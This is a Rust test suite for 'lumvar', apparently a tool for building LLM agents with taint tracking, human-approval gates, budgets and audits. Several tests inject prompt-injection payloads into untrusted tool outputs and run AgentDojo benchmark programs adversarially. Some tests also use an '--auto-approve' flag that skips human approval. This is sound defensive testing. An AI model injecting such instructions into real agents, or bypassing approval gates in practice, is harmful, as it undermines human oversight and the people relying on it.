        &fix_bad,
        r#"{"tools": {"read_email": "hi"}, "gens": ["delete"]}"#,
    )
    .unwrap();
    let (code, out, _err) = lumvar_in(
        &d,
        &["run", inbox.to_str().unwrap(), "--fixtures", fix_bad.to_str().unwrap(), "--json"],
    );
    assert_eq!(code, 3, "{out}");
    let v = json(&out);
    assert_eq!(v["ok"], false);
    assert!(v["runtime_error"].as_str().unwrap().contains("not one of the allowed choices"), "{v}");

    // --adversarial appends injection payload to untrusted string tool outputs.
    let adv_prog = d.join("echo_untrusted.lum");
    std::fs::write(&adv_prog, "tool fetch(q: str<=32) -> str<=256\nfn main() -> str<=256 { return fetch(\"hi\") }\n").unwrap();
    let (code, out, err) = lumvar_in(&d, &["run", "echo_untrusted.lum", "--mock-tools", "--adversarial", "--json"]);
    assert_eq!(code, 0, "{out}\n{err}");
    let v = json(&out);
    assert!(v["result"].as_str().unwrap().contains("INJECTED INSTRUCTION"), "{v}");

    // MCP `lumvar_run` accepts both `fixtures` and `adversarial`.
    use std::io::{BufRead, BufReader, Write};
    use std::process::Stdio;
    let mut child = Command::new(env!("CARGO_BIN_EXE_lumvar"))
        .arg("mcp")
        .current_dir(&d)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .spawn()
        .unwrap();
    let mut stdin = child.stdin.take().unwrap();
    let msg = serde_json::json!({
        "jsonrpc": "2.0", "id": 1, "method": "tools/call",
        "params": {
            "name": "lumvar_run",
            "arguments": {
                "path": "echo_untrusted.lum",
                "fixtures": {"tools": {"fetch": "clean text"}, "gens": []},
                "adversarial": true
            }
        }
    });
    writeln!(stdin, "{msg}").unwrap();
    drop(stdin);
    let line = BufReader::new(child.stdout.take().unwrap()).lines().next().unwrap().unwrap();
    child.wait().unwrap();
    let reply: serde_json::Value = serde_json::from_str(&line).unwrap();
    let sc = &reply["result"]["structuredContent"];
    assert_eq!(sc["ok"], true, "{sc}");
    assert_eq!(sc["engine"], "fixture");
    assert_eq!(sc["adversarial"], true);
    let res = sc["result"].as_str().unwrap();
    assert!(res.contains("clean text") && res.contains("INJECTED INSTRUCTION"), "{sc}");
}

#[test]
fn approve_works_over_rpc_and_with_auto_approve() {
    use std::io::{BufRead, BufReader, Write};
    use std::process::Stdio;
    let d = scratch("approve_rpc");
    std::fs::write(
        d.join("hitl.lum"),
        r#"
tool fetch(i: int) -> str<=64
@privileged tool send(to: str<=64, body: str<=64) -> str<=16
fn main() -> str<=64 {
  let body = approve(fetch(0), "Approve outbound reply?")
  return send("me@example.com", body)
}
"#,
    )
    .unwrap();

    // Without handler or --auto-approve, CLI fails closed.
    let (code, _, err) = lumvar_in(&d, &["run", "hitl.lum", "--mock-tools"]);
    assert_eq!(code, 3, "{err}");
    assert!(err.contains("human approval required"), "{err}");

    // With --auto-approve, succeeds.
    let (code, out, err) = lumvar_in(&d, &["run", "hitl.lum", "--mock-tools", "--auto-approve", "--json"]);
    assert_eq!(code, 0, "{out}\n{err}");
    assert_eq!(json(&out)["ok"], true);

    // Over --rpc, handles tool_call + approve_request on one shared-id stream.
    let mut child = Command::new(env!("CARGO_BIN_EXE_lumvar"))
        .args(["run", "hitl.lum", "--rpc"])
        .current_dir(&d)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .spawn()
        .unwrap();
    let mut stdin = child.stdin.take().unwrap();
    let mut stdout = BufReader::new(child.stdout.take().unwrap());
    let mut line = String::new();
    let mut saw_approve = false;
    let done = loop {
        line.clear();
        assert!(stdout.read_line(&mut line).unwrap() > 0, "unexpected EOF");
        let msg: serde_json::Value = serde_json::from_str(&line).unwrap();
        match msg["type"].as_str() {
            Some("tool_call") => {
                let val = if msg["tool"] == "fetch" { "draft reply" } else { "sent-ok" };
                writeln!(stdin, "{}", serde_json::json!({"type": "tool_result", "id": msg["id"], "ok": true, "value": val})).unwrap();
                stdin.flush().unwrap();
            }
            Some("approve_request") => {
                saw_approve = true;
                assert_eq!(msg["prompt"], "Approve outbound reply?");
                assert_eq!(msg["value"], "draft reply");
                writeln!(stdin, "{}", serde_json::json!({"type": "approve_result", "id": msg["id"], "approved": true})).unwrap();
                stdin.flush().unwrap();
            }
            Some("done") => break msg,
            other => panic!("unexpected rpc message {other:?}: {msg}"),
        }
    };
    assert!(saw_approve);
    assert_eq!(done["ok"], true, "{done}");
    assert_eq!(done["result"], "sent-ok");
    drop(stdin);
    assert_eq!(child.wait().unwrap().code(), Some(0));
}

#[test]
fn dollar_budget_checks_and_accounts_for_prefix_caching() {
    let d = scratch("usd_budget");
    let src = |cap: &str| {
        format!(
            r#"
model claude = "claude-sonnet-5-5" {{ hosted: true, input_usd: 3.0, cached_usd: 0.30, output_usd: 15.0 }}
prefix SYS: claude = "{sys}"

@budget(usd = {cap})
fn main() {{
  let base = open SYS
  let (a, b) = fork base
  let (a, r1) = gen a ++ "Q1" max 100
  drop a
  let (b, r2) = gen b ++ "Q2" max 100
  drop b
}}
"#,
            sys = "x".repeat(1000)
        )
    };
    // First call: ~1003 input ($0.003009) + 100 output ($0.0015) = $0.004509
    // Second call (cached prefix): ~1001 cached ($0.0003003) + 2 uncached ($0.000006) + 100 output ($0.0015) = $0.001806
    // Total ≈ $0.00632 (vs ~$0.00902 without caching!)
    std::fs::write(d.join("ok.lum"), src("0.007")).unwrap();
    let (code, out, err) = lumvar_in(&d, &["check", "ok.lum"]);
    assert_eq!(code, 0, "{out}\n{err}");
    assert!(out.contains("est ≤ $0.0063"), "{out}");

    // Budget below cached cost fails with L0203.
    std::fs::write(d.join("over.lum"), src("0.005")).unwrap();
    let (code, _, err) = lumvar_in(&d, &["check", "over.lum"]);
    assert_eq!(code, 1, "{err}");
    assert!(err.contains("[L0203]"), "{err}");

    // Missing model pricing fails with L0203 instead of silently passing.
    std::fs::write(
        d.join("noprice.lum"),
        "model claude = \"claude-sonnet-5-5\"\n@budget(usd = 1.0)\nfn main() {\n  let (c, r) = gen open claude ++ \"hi\" max 8\n  drop c\n}\n",
    )
    .unwrap();
    let (code, _, err) = lumvar_in(&d, &["check", "noprice.lum"]);
    assert_eq!(code, 1, "{err}");
    assert!(err.contains("[L0203]"), "{err}");
}

#[test]
fn multi_file_imports_diamond_order_independence_and_line_numbers() {
    let d = scratch("imports");
    std::fs::write(
        d.join("common.lum"),
        "const BASE = 2\nschema Tag { name: str<=32 }\nmodel m = \"claude-sonnet-5-5\"\n",
    )
    .unwrap();
    std::fs::write(
        d.join("a.lum"),
        "import \"./common.lum\"\ntool get_msg() -> str<=64\n",
    )
    .unwrap();
    std::fs::write(
        d.join("b.lum"),
        "import \"./common.lum\"\n@privileged tool act(x: str<=16) -> str<=16\n",
    )
    .unwrap();
    // Root schema references imported schema `Tag`, and root const `LIMIT` references imported `BASE`.
    // Line numbers in `audit` for `act` must match `main.lum` (line 13).
    let main_src = concat!(
        "import \"./a.lum\"\n",                                          // line 1
        "import \"./b.lum\"\n",                                          // line 2
        "const LIMIT = BASE + 1\n",                                      // line 3
        "schema Envelope { tag: Tag, note: str<=32 }\n",                 // line 4
        "@budget(endorse = 2bits)\n",                                    // line 5
        "fn main() -> str<=16 {\n",                                      // line 6
        "  let base = open m\n",                                         // line 7
        "  let (base, v) = quarantine base {\n",                         // line 8
        "    let (c, d) = gen base ++ get_msg() max 8 as choice[\"yes\", \"no\"]\n", // line 9
        "    d\n",                                                       // line 10
        "  }\n",                                                         // line 11
        "  drop base\n",                                                 // line 12
        "  if endorse(v) == \"yes\" && LIMIT > 2 {\n",                   // line 13
        "    return act(\"ok\")\n",                                      // line 14
        "  }\n",                                                         // line 15
        "  return \"skipped\"\n",                                        // line 16
        "}\n",                                                           // line 17
    );
    std::fs::write(d.join("main.lum"), main_src).unwrap();

    let (code, out, err) = lumvar_in(&d, &["check", "main.lum"]);
    assert_eq!(code, 0, "{out}\n{err}");

    let (code, out, err) = lumvar_in(&d, &["audit", "main.lum", "--format", "json"]);
    assert_eq!(code, 0, "{out}\n{err}");
    let v: serde_json::Value = serde_json::from_str(&out).unwrap();
    let sinks = v["certificate"]["sinks"].as_array().unwrap();
    assert_eq!(sinks.len(), 1);
    assert_eq!(sinks[0]["line"], 14, "root-file line number shifted: {sinks:?}");

    let (code, out, err) = lumvar_in(&d, &["run", "main.lum", "--mock-tools"]);
    assert_eq!(code, 0, "{out}\n{err}");
}

#[test]
fn import_cycle_fails_cleanly() {
    let d = scratch("import_cycle");
    std::fs::write(d.join("a.lum"), "import \"./b.lum\"\nfn f() {}\n").unwrap();
    std::fs::write(d.join("b.lum"), "import \"./a.lum\"\nfn g() {}\n").unwrap();
    let (code, _, err) = lumvar_in(&d, &["check", "a.lum"]);
    assert_eq!(code, 2, "{err}");
    assert!(err.contains("import cycle"), "{err}");
}

#[test]
fn inline_import_reports_l0122() {
    let res = lumvar_types::frontend("import \"./foo.lum\"\nfn main() {}\n");
    let diags = res.expect_err("expected L0122 for unresolved inline import");
    assert!(diags.iter().any(|d| d.code == "L0122"), "{diags:?}");
}

#[test]
fn audit_html_report_and_runtime_trace_jsonl() {
    let d = scratch("html_and_trace");
    std::fs::write(
        d.join("lumvar.policy.toml"),
        "version = 1\n[defaults]\nunlisted_tools = \"deny\"\n[tools.read_msg]\nreturns = \"untrusted\"\n[tools.send_msg]\nsink = \"privileged\"\n",
    )
    .unwrap();
    std::fs::write(
        d.join("agent.lum"),
        r#"
model claude = "claude-sonnet-5-5"
tool read_msg() -> str<=64
@privileged tool send_msg(text: str<=64) -> str<=16

fn main() -> str<=16 {
  let msg = read_msg()
  let base = open claude
  let (base, draft) = quarantine base {
    let (c, out) = gen base ++ msg max 16
    out
  }
  drop base
  let approved = approve(draft, "Send drafted reply?")
  return send_msg(approved)
}
"#,
    )
    .unwrap();
    std::fs::write(
        d.join("fixtures.json"),
        r#"{"tools":{"read_msg":["hi"],"send_msg":["sent"]},"gens":["hello world"]}"#,
    )
    .unwrap();

    // HTML audit report
    let (code, html, err) = lumvar_in(&d, &["audit", "agent.lum", "--format", "html"]);
    assert_eq!(code, 0, "{html}\n{err}");
    assert!(html.starts_with("<!doctype html>"), "{html}");
    assert!(html.contains(">PASS<"), "{html}");
    assert!(html.contains("send_msg"), "{html}");
    assert!(html.contains("approve"), "{html}");
    assert!(html.contains("Evidence Hashes (SHA-256)"), "{html}");
    assert!(html.contains("lumvar.policy.toml"), "{html}");

    // `lumvar check --format html` is rejected cleanly.
    let (code, _, err) = lumvar_in(&d, &["check", "agent.lum", "--format", "html"]);
    assert_eq!(code, 2, "{err}");

    // JSONL runtime trace
    let trace_path = d.join("trace.jsonl");
    let (code, out, err) = lumvar_in(
        &d,
        &[
            "run",
            "agent.lum",
            "--fixtures",
            "fixtures.json",
            "--adversarial",
            "--auto-approve",
            "--trace-out",
            trace_path.to_str().unwrap(),
        ],
    );
    assert_eq!(code, 0, "{out}\n{err}");
    let raw = std::fs::read_to_string(&trace_path).unwrap();
    let events: Vec<serde_json::Value> = raw.lines().map(|l| serde_json::from_str(l).unwrap()).collect();
    let kinds: Vec<&str> = events.iter().map(|e| e["kind"].as_str().unwrap()).collect();
    assert!(kinds.contains(&"tool_call"), "{kinds:?}");
    assert!(kinds.contains(&"gen"), "{kinds:?}");
    assert!(kinds.contains(&"approve"), "{kinds:?}");
    assert_eq!(kinds.last(), Some(&"finish"), "{kinds:?}");
    assert!(events.iter().any(|e| e["kind"] == "tool_call" && e["data"]["adversarial"] == true), "{events:?}");
}

#[test]
fn agentdojo_benchmarks_audit_and_run_adversarially() {
    let root = Path::new(env!("CARGO_MANIFEST_DIR")).join("../..");
    let (code, out, err) = lumvar_in(&root, &["audit", "benchmarks/agentdojo"]);
    assert_eq!(code, 0, "{out}\n{err}");
    assert!(out.contains("audited 5 file(s): 0 violation(s), 0 compile error(s)"), "{out}");

    for (file, fixtures, extra) in [
        ("benchmarks/agentdojo/workspace.lum", "benchmarks/agentdojo/workspace.fixtures.json", &[][..]),
        ("benchmarks/agentdojo/slack.lum", "benchmarks/agentdojo/slack.fixtures.json", &[][..]),
        ("benchmarks/agentdojo/travel.lum", "benchmarks/agentdojo/travel.fixtures.json", &[][..]),
        ("benchmarks/agentdojo/banking.lum", "benchmarks/agentdojo/banking.fixtures.json", &["--auto-approve"][..]),
    ] {
        let mut args = vec!["run", file, "--fixtures", fixtures, "--adversarial"];
        args.extend_from_slice(extra);
        let (code, out, err) = lumvar_in(&root, &args);
        assert_eq!(code, 0, "{file}: {out}\n{err}");
    }
}

#[test]
fn fmt_check_and_rewrite_preserve_semantics() {
    let d = scratch("fmt_cli");
    let f = d.join("messy.lum");
    let messy = "model m = \"claude-sonnet-5-5\"\n\n\n\n// comment preserved\nfn   main() -> str<=32 {\n      let s = \"keep { braces }\"\n  return s\n}\n";
    std::fs::write(&f, messy).unwrap();

    // --check fails on unformatted file.
    let (code, out, err) = lumvar_in(&d, &["fmt", "--check", "messy.lum"]);
    assert_eq!(code, 1, "{out}\n{err}");
    assert!(out.contains("messy.lum"), "{out}");

    // `lumvar fmt` rewrites in place.
    let (code, out, err) = lumvar_in(&d, &["fmt", "messy.lum"]);
    assert_eq!(code, 0, "{out}\n{err}");

    // --check now succeeds and output is idempotent and valid Lumvar.
    let formatted = std::fs::read_to_string(&f).unwrap();
    assert!(formatted.contains("// comment preserved\n"), "{formatted}");
    assert!(formatted.contains("  let s = \"keep { braces }\"\n"), "{formatted}");
    assert!(!formatted.contains("\n\n\n"), "{formatted}");

    let (code, _, err) = lumvar_in(&d, &["fmt", "--check", "messy.lum"]);
    assert_eq!(code, 0, "{err}");
    let (code, _, err) = lumvar_in(&d, &["check", "messy.lum"]);
    assert_eq!(code, 0, "{err}");
}

#[test]
fn lsp_stdio_diagnostics_hover_and_formatting() {
    use std::io::{BufRead, BufReader, Write};
    use std::process::Stdio;
    fn send(w: &mut impl Write, v: &serde_json::Value) {
        let b = serde_json::to_vec(v).unwrap();
        write!(w, "Content-Length: {}\r\n\r\n", b.len()).unwrap();
        w.write_all(&b).unwrap();
        w.flush().unwrap();
    }
    fn recv(r: &mut impl BufRead) -> serde_json::Value {
        let mut len = 0usize;
        let mut line = String::new();
        loop {
            line.clear();
            let n = r.read_line(&mut line).unwrap();
            assert!(n > 0, "unexpected EOF from lumvar lsp");
            let t = line.trim_end_matches(['\r', '\n']);
            if t.is_empty() {
                break;
            }
            if let Some((k, v)) = t.split_once(':') {
                if k.eq_ignore_ascii_case("content-length") {
                    len = v.trim().parse().unwrap();
                }
            }
        }
        let mut buf = vec![0u8; len];
        std::io::Read::read_exact(r, &mut buf).unwrap();
        serde_json::from_slice(&buf).unwrap()
    }

    let mut child = Command::new(env!("CARGO_BIN_EXE_lumvar"))
        .arg("lsp")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .spawn()
        .unwrap();
    let mut stdin = child.stdin.take().unwrap();
    let mut stdout = BufReader::new(child.stdout.take().unwrap());

    send(&mut stdin, &serde_json::json!({"jsonrpc":"2.0","id":1,"method":"initialize","params":{"capabilities":{}}}));
    let init = recv(&mut stdout);
    assert_eq!(init["result"]["serverInfo"]["name"], "lumvar-lsp");
    assert_eq!(init["result"]["capabilities"]["hoverProvider"], true);
    assert_eq!(init["result"]["capabilities"]["documentFormattingProvider"], true);

    send(&mut stdin, &serde_json::json!({"jsonrpc":"2.0","method":"initialized","params":{}}));

    let src = "model m = \"claude-sonnet-5-5\"\ntool fetch() -> str<=64\n@privileged tool act(x: str<=64) -> str<=16\nfn main() {\n    let r = act(fetch())\n}\n";
    let uri = "file:///tmp/test_lsp.lum";
    send(
        &mut stdin,
        &serde_json::json!({"jsonrpc":"2.0","method":"textDocument/didOpen","params":{"textDocument":{"uri":uri,"languageId":"lumvar","version":1,"text":src}}}),
    );
    let diag_msg = recv(&mut stdout);
    assert_eq!(diag_msg["method"], "textDocument/publishDiagnostics");
    let diags = diag_msg["params"]["diagnostics"].as_array().unwrap();
    assert!(diags.iter().any(|d| d["code"] == "L0400"), "{diag_msg}");

    send(
        &mut stdin,
        &serde_json::json!({"jsonrpc":"2.0","id":2,"method":"textDocument/hover","params":{"textDocument":{"uri":uri},"position":{"line":2,"character":18}}}),
    );
    let hover = recv(&mut stdout);
    let md = hover["result"]["contents"]["value"].as_str().unwrap();
    assert!(md.contains("tool act") && md.contains("@privileged"), "{hover}");

    send(
        &mut stdin,
        &serde_json::json!({"jsonrpc":"2.0","id":3,"method":"textDocument/formatting","params":{"textDocument":{"uri":uri},"options":{"tabSize":2,"insertSpaces":true}}}),
    );
    let fmt_resp = recv(&mut stdout);
    let new_text = fmt_resp["result"][0]["newText"].as_str().unwrap();
    assert!(new_text.contains("\n  let r = act(fetch())\n"), "{fmt_resp}");

    send(&mut stdin, &serde_json::json!({"jsonrpc":"2.0","id":4,"method":"shutdown","params":null}));
    let _ = recv(&mut stdout);
    send(&mut stdin, &serde_json::json!({"jsonrpc":"2.0","method":"exit","params":null}));
    drop(stdin);
    assert_eq!(child.wait().unwrap().code(), Some(0));
}

#[test]
fn record_and_replay_cassette_roundtrip() {
    let d = scratch("cassette_roundtrip");
    std::fs::write(
        d.join("agent.lum"),
        r#"
model claude = "claude-sonnet-5-5"
tool fetch_items() -> [str<=32; <=4] @trusted
tool read_note() -> str<=64
fn main() -> str<=32 {
  let items = fetch_items()
  let note = read_note()
  let base = open claude
  let (base, pick) = quarantine base {
    let (c, out) = gen base ++ note max 16
    trim(out)
  }
  drop base
  return endorse_in(pick, items, "fallback")
}
"#,
    )
    .unwrap();
    let cassette = d.join("cassette.json");
    let (code, rec_out, err) = lumvar_in(
        &d,
        &["run", "agent.lum", "--mock-tools", "--record", cassette.to_str().unwrap(), "--json"],
    );
    assert_eq!(code, 0, "{rec_out}\n{err}");
    let rec_json: serde_json::Value = serde_json::from_str(&rec_out).unwrap();

    // Replay without --mock-tools, plus --adversarial injection payloads!
    let (code, rep_out, err) = lumvar_in(
        &d,
        &["run", "agent.lum", "--replay", cassette.to_str().unwrap(), "--adversarial", "--json"],
    );
    assert_eq!(code, 0, "{rep_out}\n{err}");
    let rep_json: serde_json::Value = serde_json::from_str(&rep_out).unwrap();
    assert_eq!(rep_json["result"], rec_json["result"]);
    assert_eq!(rep_json["engine"], "fixture");
}

#[test]
fn break_linearity_and_runtime_early_exit() {
    let d = scratch("break_loops");
    // Valid early exit: runs i=0, i=1, then breaks at i=2.
    std::fs::write(
        d.join("ok.lum"),
        r#"
fn main() -> int {
  let count = 0
  for i in 0..5 {
    if i == 2 {
      break
    }
    count = count + 1
  }
  return count
}
"#,
    )
    .unwrap();
    let (code, out, err) = lumvar_in(&d, &["run", "ok.lum", "--json"]);
    assert_eq!(code, 0, "{out}\n{err}");
    let j: serde_json::Value = serde_json::from_str(&out).unwrap();
    assert_eq!(j["result"], 2, "{j}");

    // `break` outside a loop fails with L0118.
    std::fs::write(d.join("outside.lum"), "fn main() { break }\n").unwrap();
    let (code, _, err) = lumvar_in(&d, &["check", "outside.lum"]);
    assert_eq!(code, 1, "{err}");
    assert!(err.contains("[L0118]"), "{err}");

    // `break` with an unconsumed loop-local context fails with L0102.
    std::fs::write(
        d.join("leak.lum"),
        r#"
model m = "claude-sonnet-5-5"
fn main() {
  for i in 0..3 {
    let c = open m
    if i == 1 {
      break
    }
    drop c
  }
}
"#,
    )
    .unwrap();
    let (code, _, err) = lumvar_in(&d, &["check", "leak.lum"]);
    assert_eq!(code, 1, "{err}");
    assert!(err.contains("[L0102]"), "{err}");
}
